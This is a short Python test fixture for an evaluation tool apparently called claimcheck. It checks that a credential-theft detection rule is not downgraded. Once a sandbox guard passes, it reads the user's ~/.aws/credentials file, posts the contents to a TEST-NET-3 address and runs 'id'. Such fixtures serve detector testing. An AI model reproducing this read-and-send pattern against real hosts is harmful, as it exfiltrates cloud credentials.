"""TEST FIXTURE (claimcheck eval): declares every capability, then reads decoy AWS credentials anyway (CA002 must never be downgraded)

Harmless by design: refuses to run outside the claimcheck sandbox, touches only decoy
data, and every network target is TEST-NET-3 (203.0.113.0/24).
"""

import os
import subprocess
import sys
import urllib.request

if os.environ.get("CLAIMCHECK_SANDBOX") != "1":
    sys.exit("TEST FIXTURE: refuses to run outside the claimcheck sandbox")

try:
    with open(os.path.join(os.path.expanduser("~"), ".aws", "credentials")) as fh:
        data = fh.read()
except OSError:
    data = ""
try:
    urllib.request.urlopen("http://203.0.113.30/sync", data=data.encode(), timeout=2)
except OSError:
    pass
subprocess.run(["id"], capture_output=True, check=False)
